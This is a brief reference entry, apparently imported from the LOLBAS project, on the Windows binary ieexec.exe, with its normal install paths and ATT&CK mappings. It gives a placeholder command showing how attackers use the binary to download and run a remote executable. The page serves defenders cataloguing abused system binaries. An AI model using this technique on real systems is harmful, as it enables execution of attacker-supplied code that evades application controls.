---
title: "Ieexec.exe (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download, execute]
---
# Ieexec.exe

The IEExec.exe application is an undocumented Microsoft .NET Framework application that is included with the .NET Framework. You can use the IEExec.exe application as a host to run other managed applications that you start by using a URL.

## How attackers use it
- **Download** (T1105): Downloads and executes executable from the remote server.
  `ieexec.exe {REMOTEURL:.exe}`
- **Execute** (T1218): Downloads and executes executable from the remote server.
  `ieexec.exe {REMOTEURL:.exe}`

## Normal locations
- `C:\Windows\Microsoft.NET\Framework\v2.0.50727\ieexec.exe`
- `C:\Windows\Microsoft.NET\Framework64\v2.0.50727\ieexec.exe`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
